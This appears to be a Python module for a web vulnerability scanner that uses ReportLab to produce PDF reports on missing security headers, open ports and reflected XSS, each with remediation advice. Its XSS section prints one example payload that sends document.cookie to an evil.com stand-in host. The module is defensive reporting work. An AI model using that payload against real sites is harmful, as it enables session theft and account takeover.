from reportlab.lib.pagesizes import letter
from reportlab.lib import colors
from reportlab.lib.styles import getSampleStyleSheet, ParagraphStyle
from reportlab.lib.units import inch
from reportlab.platypus import (
    SimpleDocTemplate, Paragraph, Spacer, Table, TableStyle, HRFlowable, KeepTogether
)
from reportlab.lib.enums import TA_LEFT, TA_CENTER
import io
import datetime
import html

def safe(text: str) -> str:
    """Escape special XML/HTML chars so ReportLab's paragraph parser doesn't choke."""
    return html.escape(str(text))

# ─── Knowledge Base ───────────────────────────────────────────────────────────

HEADER_KNOWLEDGE = {
    "Strict-Transport-Security": {
        "description": "Tells browsers to always use HTTPS, never HTTP.",
        "exploit": (
            "An attacker on the same network (e.g., café Wi-Fi) can perform a "
            "SSL-stripping attack — they silently downgrade your HTTPS connection to "
            "plain HTTP and intercept all traffic, including passwords and session cookies."
        ),
        "fix": (
            "Add this header to your server responses:\n"
            "  Strict-Transport-Security: max-age=31536000; includeSubDomains; preload\n"
            "Then submit your domain to https://hstspreload.org to be hardcoded into browsers."
        ),
        "severity": "HIGH",
    },
    "Content-Security-Policy": {
        "description": "Restricts which scripts, styles, and resources can load on the page.",
        "exploit": (
            "Without CSP, an attacker who injects malicious JavaScript (via XSS or a "
            "compromised third-party script) can freely steal cookies, redirect users, "
            "or log every keystroke — since the browser has no rules to block it."
        ),
        "fix": (
            "Start with a strict policy and loosen as needed:\n"
            "  Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none';\n"
            "Use https://csp-evaluator.withgoogle.com to validate your policy."
        ),
        "severity": "HIGH",
    },
    "X-Frame-Options": {
        "description": "Prevents your site from being loaded inside an <iframe>.",
        "exploit": (
            "Without this, attackers use Clickjacking: they embed your site invisibly "
            "inside their own page and trick users into clicking buttons (like 'Confirm Transfer') "
            "thinking they're interacting with something harmless."
        ),
        "fix": (
            "Add to your server config:\n"
            "  X-Frame-Options: DENY\n"
            "Or use the newer CSP directive: frame-ancestors 'none';\n"
            "In Nginx: add_header X-Frame-Options 'DENY';\n"
            "In Apache: Header always append X-Frame-Options DENY"
        ),
        "severity": "MEDIUM",
    },
    "X-Content-Type-Options": {
        "description": "Stops browsers from guessing (MIME-sniffing) the content type.",
        "exploit": (
            "An attacker can upload a file that looks like an image but contains JavaScript. "
            "Without this header, IE/Chrome may execute it as a script, enabling stored XSS "
            "attacks even when you think you're only serving images."
        ),
        "fix": (
            "Add this single header to all responses:\n"
            "  X-Content-Type-Options: nosniff\n"
            "In Nginx: add_header X-Content-Type-Options 'nosniff' always;\n"
            "In Apache: Header always set X-Content-Type-Options 'nosniff'"
        ),
        "severity": "LOW",
    },
}

PORT_KNOWLEDGE = {
    21: {
        "name": "FTP",
        "exploit": (
            "FTP transmits usernames and passwords in plain text. An attacker on the network "
            "can capture credentials with a simple packet sniffer like Wireshark. Anonymous "
            "FTP misconfiguration can also expose the entire filesystem."
        ),
        "fix": (
            "Disable FTP completely if not needed. Replace with SFTP (port 22) or FTPS.\n"
            "If FTP is required: disable anonymous login, enforce strong passwords, "
            "and restrict access via firewall to trusted IPs only."
        ),
        "severity": "CRITICAL",
    },
    22: {
        "name": "SSH",
        "exploit": (
            "Exposed SSH is a constant target for automated brute-force attacks. "
            "Default credentials, weak passwords, or outdated SSH versions (e.g. SSHv1) "
            "can give an attacker full root shell access to your server."
        ),
        "fix": (
            "1. Disable password auth — use SSH key pairs only (PasswordAuthentication no)\n"
            "2. Change default port from 22 to a high port (e.g. 2222) to reduce noise.\n"
            "3. Use fail2ban to auto-ban IPs after repeated failed attempts.\n"
            "4. Restrict SSH access by IP using firewall rules (ufw allow from YOUR_IP to any port 22)."
        ),
        "severity": "HIGH",
    },
    8080: {
        "name": "HTTP Alternate",
        "exploit": (
            "Port 8080 is often used by development servers, admin panels, or proxy services "
            "that were never meant to be public. These may lack authentication, run old software, "
            "or expose sensitive configuration endpoints."
        ),
        "fix": (
            "If this port is not intentionally public:\n"
            "1. Block it at the firewall: ufw deny 8080\n"
            "2. If it's a dev server, bind it to 127.0.0.1 only.\n"
            "3. If it's a proxy/admin panel, put it behind authentication and HTTPS."
        ),
        "severity": "MEDIUM",
    },
}

SEVERITY_COLORS = {
    "CRITICAL": colors.HexColor("#dc2626"),
    "HIGH":     colors.HexColor("#ea580c"),
    "MEDIUM":   colors.HexColor("#d97706"),
    "LOW":      colors.HexColor("#65a30d"),
    "INFO":     colors.HexColor("#0891b2"),
}

# ─── PDF Builder ──────────────────────────────────────────────────────────────

def generate_report_pdf(session_data: dict) -> io.BytesIO:
    buffer = io.BytesIO()
    doc = SimpleDocTemplate(
        buffer, pagesize=letter,
        rightMargin=0.75 * inch, leftMargin=0.75 * inch,
        topMargin=0.75 * inch, bottomMargin=0.75 * inch
    )

    styles = getSampleStyleSheet()
    DARK = colors.HexColor("#0a0a0a")
    GREEN = colors.HexColor("#10b981")
    WHITE = colors.white
    LIGHT_GRAY = colors.HexColor("#f5f5f5")
    CARD_BG = colors.HexColor("#171717")

    # Custom styles
    title_style = ParagraphStyle("ReportTitle", fontSize=26, leading=32, textColor=WHITE,
                                  fontName="Helvetica-Bold", spaceAfter=4, alignment=TA_LEFT)
    subtitle_style = ParagraphStyle("Subtitle", fontSize=11, textColor=GREEN,
                                     fontName="Helvetica", spaceAfter=16)
    section_style = ParagraphStyle("Section", fontSize=15, leading=20, textColor=GREEN,
                                    fontName="Helvetica-Bold", spaceBefore=20, spaceAfter=8)
    card_title_style = ParagraphStyle("CardTitle", fontSize=12, textColor=WHITE,
                                       fontName="Helvetica-Bold", spaceAfter=4)
    body_style = ParagraphStyle("Body", fontSize=9, leading=14, textColor=LIGHT_GRAY,
                                 fontName="Helvetica", spaceAfter=6)
    label_style = ParagraphStyle("Label", fontSize=8, textColor=GREEN,
                                  fontName="Helvetica-Bold", spaceBefore=6, spaceAfter=2)
    code_style = ParagraphStyle("Code", fontSize=8, leading=12, textColor=GREEN,
                                 fontName="Courier", backColor=DARK, spaceAfter=6,
                                 leftIndent=8, rightIndent=8, borderPadding=6)
    missing_style = ParagraphStyle("Missing", fontSize=9, textColor=colors.HexColor("#f87171"),
                                    fontName="Helvetica-Bold")
    ok_style = ParagraphStyle("OK", fontSize=9, textColor=GREEN, fontName="Helvetica-Bold")

    story = []

    # ── Cover ──────────────────────────────────────────────────────────────────
    cover = Table(
        [[Paragraph("VULNSCAN.io", ParagraphStyle("Brand", fontSize=9, textColor=GREEN, fontName="Helvetica-Bold")),
          Paragraph("SECURITY REPORT", ParagraphStyle("Tag", fontSize=9, textColor=LIGHT_GRAY, fontName="Helvetica", alignment=2))]],
        colWidths=[3.5 * inch, 3.5 * inch]
    )
    cover.setStyle(TableStyle([
        ('BACKGROUND', (0, 0), (-1, -1), CARD_BG),
        ('TOPPADDING', (0, 0), (-1, -1), 10),
        ('BOTTOMPADDING', (0, 0), (-1, -1), 10),
        ('LEFTPADDING', (0, 0), (-1, -1), 12),
        ('RIGHTPADDING', (0, 0), (-1, -1), 12),
    ]))
    story.append(cover)
    story.append(Spacer(1, 20))
    story.append(Paragraph("Security Vulnerability Report", title_style))
    story.append(Paragraph(f"Target: {safe(session_data['target_url'])}", subtitle_style))
    scan_date = session_data.get('created_at')
    if isinstance(scan_date, datetime.datetime):
        date_str = scan_date.strftime('%B %d, %Y at %H:%M UTC')
    else:
        date_str = str(scan_date)
    story.append(Paragraph(f"Scan Date: {date_str}", body_style))
    story.append(HRFlowable(width="100%", thickness=1, color=GREEN, spaceAfter=24))

    scan_data = session_data['scan_data']
    findings = []  # collect all findings for summary

    # ── 1. SECURITY HEADERS ────────────────────────────────────────────────────
    story.append(Paragraph("1. Security Headers Analysis", section_style))
    header_data = scan_data.get("headers", {})

    # v2.0 structured format: header_data has 'checks', 'meta', 'missing', 'risk_level'
    # Fall back gracefully to flat dict for old sessions.
    header_checks = header_data.get("checks", {})
    header_meta   = header_data.get("meta", {})
    header_error  = header_data.get("error", "")

    # If no 'checks' key this is an old-format result — build a compat dict
    if not header_checks:
        KNOWN_HEADERS = {
            "Strict-Transport-Security", "Content-Security-Policy",
            "X-Frame-Options", "X-Content-Type-Options",
        }
        for k, v in header_data.items():
            if k in KNOWN_HEADERS:
                header_checks[k] = {"present": bool(v)}

    # Scan-level metadata note
    if header_meta.get("redirected"):
        story.append(Paragraph(
            f"ℹ  Redirect detected → Final URL analysed: {safe(header_meta.get('final_url', ''))}",
            body_style))
    if header_meta.get("hsts_via_preload"):
        story.append(Paragraph(
            "ℹ  HSTS is enforced via the Chrome preload list (no response header required).",
            body_style))

    for header, info_dict in header_checks.items():
        present   = info_dict.get("present", False) if isinstance(info_dict, dict) else bool(info_dict)
        via_pre   = isinstance(info_dict, dict) and info_dict.get("via_preload")
        via_csp   = isinstance(info_dict, dict) and info_dict.get("via_csp")

        info      = HEADER_KNOWLEDGE.get(header)
        severity  = info["severity"] if info else "INFO"
        sev_color = SEVERITY_COLORS.get(severity, colors.grey)

        label = header
        if via_pre: label += " (preload list)"
        if via_csp: label += " (via CSP)"

        if present:
            row = Table(
                [[Paragraph(safe(label), ok_style),
                  Paragraph("✓  PRESENT", ok_style)]],
                colWidths=[4.5 * inch, 2.5 * inch]
            )
            row.setStyle(TableStyle([
                ('BACKGROUND', (0, 0), (-1, -1), CARD_BG),
                ('TOPPADDING', (0, 0), (-1, -1), 8),
                ('BOTTOMPADDING', (0, 0), (-1, -1), 8),
                ('LEFTPADDING', (0, 0), (-1, -1), 10),
                ('RIGHTPADDING', (0, 0), (-1, -1), 10),
                ('BOX', (0, 0), (-1, -1), 0.5, GREEN),
            ]))
            story.append(row)
            story.append(Spacer(1, 6))
        else:
            findings.append(f"Missing header: {header} ({severity})")
            block = []
            badge_cell = Paragraph(f"  {severity}  ", ParagraphStyle(
                "Badge", fontSize=8, fontName="Helvetica-Bold",
                textColor=WHITE, backColor=sev_color))
            header_row = Table(
                [[Paragraph(f"✗  {header}", missing_style), badge_cell]],
                colWidths=[4.5 * inch, 2.5 * inch]
            )
            header_row.setStyle(TableStyle([
                ('BACKGROUND', (0, 0), (-1, -1), colors.HexColor("#1a0505")),
                ('TOPPADDING', (0, 0), (-1, -1), 8),
                ('BOTTOMPADDING', (0, 0), (-1, -1), 8),
                ('LEFTPADDING', (0, 0), (-1, -1), 10),
                ('RIGHTPADDING', (0, 0), (-1, -1), 10),
                ('BOX', (0, 0), (-1, -1), 1, colors.HexColor("#dc2626")),
            ]))
            block.append(header_row)

            if info:
                detail_data = [
                    [Paragraph("🔍  What it does", label_style),
                     Paragraph(safe(info["description"]), body_style)],
                    [Paragraph("💀  How a hacker exploits this", label_style),
                     Paragraph(safe(info["exploit"]), body_style)],
                    [Paragraph("🔧  How to fix it", label_style),
                     Paragraph(safe(info["fix"]).replace("\n", "<br/>"), code_style)],
                ]
                detail_table = Table(detail_data, colWidths=[2 * inch, 5 * inch])
                detail_table.setStyle(TableStyle([
                    ('BACKGROUND', (0, 0), (-1, -1), CARD_BG),
                    ('VALIGN', (0, 0), (-1, -1), 'TOP'),
                    ('TOPPADDING', (0, 0), (-1, -1), 8),
                    ('BOTTOMPADDING', (0, 0), (-1, -1), 8),
                    ('LEFTPADDING', (0, 0), (-1, -1), 10),
                    ('RIGHTPADDING', (0, 0), (-1, -1), 10),
                    ('LINEBELOW', (0, 0), (-1, -2), 0.5, colors.HexColor("#262626")),
                    ('BOX', (0, 0), (-1, -1), 0.5, colors.HexColor("#dc2626")),
                ]))
                block.append(detail_table)

            story.append(KeepTogether(block))
            story.append(Spacer(1, 8))

    if header_error:
        story.append(Paragraph(f"⚠ Scan error: {safe(header_error)}", body_style))

    # ── 2. PORT SCANNING ───────────────────────────────────────────────────────
    story.append(Paragraph("2. Open Port Analysis", section_style))
    port_data   = scan_data.get("ports", {})
    # v2.0: ports nested under 'ports' key with object values; v1 was a flat dict
    raw_ports   = port_data.get("ports", port_data)  # fallback to flat dict
    open_ports  = {}
    for p, v in raw_ports.items():
        try:
            port_num = int(p)
        except (ValueError, TypeError):
            continue
        state = v.get("state", v) if isinstance(v, dict) else v
        if state == "Open":
            open_ports[port_num] = state

    if not open_ports and "error" not in port_data:
        story.append(Paragraph("✓  No unexpected open ports detected.", body_style))
    elif "error" in port_data:
        story.append(Paragraph(f"⚠ Scan error: {port_data['error']}", body_style))
    else:
        for port, status in {int(p): (v.get('state', v) if isinstance(v, dict) else v)
                             for p, v in raw_ports.items()
                             if str(p).isdigit()}.items():
            info = PORT_KNOWLEDGE.get(port)
            is_open = status == "Open"
            if is_open and info:
                findings.append(f"Open port {port} ({info['name']}) — {info['severity']}")
                sev_color = SEVERITY_COLORS.get(info["severity"], colors.grey)
                badge_cell = Paragraph(f"  {info['severity']}  ", ParagraphStyle(
                    "Badge2", fontSize=8, fontName="Helvetica-Bold",
                    textColor=WHITE, backColor=sev_color))
                header_row = Table(
                    [[Paragraph(f"✗  Port {port} — {info['name']} — OPEN", missing_style), badge_cell]],
                    colWidths=[4.5 * inch, 2.5 * inch]
                )
                header_row.setStyle(TableStyle([
                    ('BACKGROUND', (0, 0), (-1, -1), colors.HexColor("#1a0505")),
                    ('TOPPADDING', (0, 0), (-1, -1), 8),
                    ('BOTTOMPADDING', (0, 0), (-1, -1), 8),
                    ('LEFTPADDING', (0, 0), (-1, -1), 10),
                    ('RIGHTPADDING', (0, 0), (-1, -1), 10),
                    ('BOX', (0, 0), (-1, -1), 1, colors.HexColor("#dc2626")),
                ]))
                detail_data = [
                    [Paragraph("💀  How a hacker exploits this", label_style),
                     Paragraph(safe(info["exploit"]), body_style)],
                    [Paragraph("🔧  How to fix it", label_style),
                     Paragraph(safe(info["fix"]).replace("\n", "<br/>"), code_style)],
                ]
                detail_table = Table(detail_data, colWidths=[2 * inch, 5 * inch])
                detail_table.setStyle(TableStyle([
                    ('BACKGROUND', (0, 0), (-1, -1), CARD_BG),
                    ('VALIGN', (0, 0), (-1, -1), 'TOP'),
                    ('TOPPADDING', (0, 0), (-1, -1), 8),
                    ('BOTTOMPADDING', (0, 0), (-1, -1), 8),
                    ('LEFTPADDING', (0, 0), (-1, -1), 10),
                    ('RIGHTPADDING', (0, 0), (-1, -1), 10),
                    ('LINEBELOW', (0, 0), (-1, -2), 0.5, colors.HexColor("#262626")),
                    ('BOX', (0, 0), (-1, -1), 0.5, colors.HexColor("#dc2626")),
                ]))
                story.append(KeepTogether([header_row, detail_table]))
                story.append(Spacer(1, 8))
            elif is_open:
                # Open but no specific guidance
                row = Table(
                    [[Paragraph(f"⚠  Port {port} — OPEN (no specific advisory)", body_style)]],
                    colWidths=[7 * inch]
                )
                row.setStyle(TableStyle([
                    ('BACKGROUND', (0, 0), (-1, -1), colors.HexColor("#1a1200")),
                    ('BOX', (0, 0), (-1, -1), 0.5, colors.HexColor("#d97706")),
                    ('TOPPADDING', (0, 0), (-1, -1), 6),
                    ('BOTTOMPADDING', (0, 0), (-1, -1), 6),
                    ('LEFTPADDING', (0, 0), (-1, -1), 10),
                ]))
                story.append(row)
                story.append(Spacer(1, 6))
            else:
                row = Table(
                    [[Paragraph(f"✓  Port {port} — CLOSED", ok_style)]],
                    colWidths=[7 * inch]
                )
                row.setStyle(TableStyle([
                    ('BACKGROUND', (0, 0), (-1, -1), CARD_BG),
                    ('BOX', (0, 0), (-1, -1), 0.5, GREEN),
                    ('TOPPADDING', (0, 0), (-1, -1), 6),
                    ('BOTTOMPADDING', (0, 0), (-1, -1), 6),
                    ('LEFTPADDING', (0, 0), (-1, -1), 10),
                ]))
                story.append(row)
                story.append(Spacer(1, 4))

    # ── 3. XSS ────────────────────────────────────────────────────────────────
    story.append(Paragraph("3. Cross-Site Scripting (XSS) Analysis", section_style))
    xss = scan_data.get("xss_check", {})
    story.append(Paragraph(f"Forms analyzed: {xss.get('forms_found', 0)}", body_style))

    vulns = xss.get("vulnerabilities", [])
    if vulns:
        for v in vulns:
            findings.append("Potential Reflected XSS via GET form")
            block = []
            header_row = Table(
                [[Paragraph("✗  Potential Reflected XSS", missing_style),
                  Paragraph("  HIGH  ", ParagraphStyle("XSSBadge", fontSize=8, fontName="Helvetica-Bold",
                                                        textColor=WHITE, backColor=SEVERITY_COLORS["HIGH"]))]],
                colWidths=[4.5 * inch, 2.5 * inch]
            )
            header_row.setStyle(TableStyle([
                ('BACKGROUND', (0, 0), (-1, -1), colors.HexColor("#1a0505")),
                ('TOPPADDING', (0, 0), (-1, -1), 8),
                ('BOTTOMPADDING', (0, 0), (-1, -1), 8),
                ('LEFTPADDING', (0, 0), (-1, -1), 10),
                ('BOX', (0, 0), (-1, -1), 1, colors.HexColor("#dc2626")),
            ]))
            detail_data = [
                [Paragraph("🎯  Finding", label_style),
                 Paragraph(f"Form at <b>{safe(v.get('action', '/'))}</b> uses GET method with inputs: "
                           f"{safe(', '.join(v.get('inputs', [])))}", body_style)],
                [Paragraph("💀  How a hacker exploits this", label_style),
                 Paragraph(
                     "An attacker crafts a URL like:<br/>"
                     f"  {safe(session_data['target_url'])}{safe(v.get('action', '/'))}?q=&lt;script&gt;document.location=&#39;https://evil.com/steal?c=&#39;+document.cookie&lt;/script&gt;<br/>"
                     "They send this link to victims. When clicked, the script runs in the victim's browser, "
                     "stealing their session cookie and sending it to the attacker's server — "
                     "giving the attacker full account takeover without knowing the password.",
                     body_style)],
                [Paragraph("🔧  How to fix it", label_style),
                 Paragraph(
                     "1. Use POST instead of GET for forms that process sensitive data.<br/>"
                     "2. Validate and sanitize ALL user input server-side.<br/>"
                     "3. Escape output: use htmlspecialchars() in PHP, Jinja2 auto-escaping, React JSX, etc.<br/>"
                     "4. Set a strong Content-Security-Policy header (see Section 1).<br/>"
                     "5. Set the HttpOnly flag on session cookies so JS cannot access them.",
                     code_style)],
            ]
            detail_table = Table(detail_data, colWidths=[2 * inch, 5 * inch])
            detail_table.setStyle(TableStyle([
                ('BACKGROUND', (0, 0), (-1, -1), CARD_BG),
                ('VALIGN', (0, 0), (-1, -1), 'TOP'),
                ('TOPPADDING', (0, 0), (-1, -1), 8),
                ('BOTTOMPADDING', (0, 0), (-1, -1), 8),
                ('LEFTPADDING', (0, 0), (-1, -1), 10),
                ('RIGHTPADDING', (0, 0), (-1, -1), 10),
                ('LINEBELOW', (0, 0), (-1, -2), 0.5, colors.HexColor("#262626")),
                ('BOX', (0, 0), (-1, -1), 0.5, colors.HexColor("#dc2626")),
            ]))
            block.append(header_row)
            block.append(detail_table)
            story.append(KeepTogether(block))
            story.append(Spacer(1, 8))
    else:
        story.append(Paragraph("✓  No obvious reflected XSS vulnerabilities detected.", body_style))

    # ── 4. SUMMARY ────────────────────────────────────────────────────────────
    story.append(HRFlowable(width="100%", thickness=1, color=GREEN, spaceBefore=20, spaceAfter=12))
    story.append(Paragraph("4. Summary of Findings", section_style))
    if findings:
        for f in findings:
            story.append(Paragraph(f"  •  {f}", body_style))
    else:
        story.append(Paragraph("✓  No critical vulnerabilities found. Keep maintaining good security hygiene!", body_style))

    story.append(Spacer(1, 16))
    story.append(Paragraph(
        "This report was generated by VULNSCAN.io. This is a lite scan — "
        "it does not replace a full penetration test. Always consult a security professional "
        "before making changes to production systems.",
        ParagraphStyle("Disclaimer", fontSize=8, textColor=colors.grey, fontName="Helvetica", alignment=TA_CENTER)
    ))

    doc.build(story)
    buffer.seek(0)
    return buffer
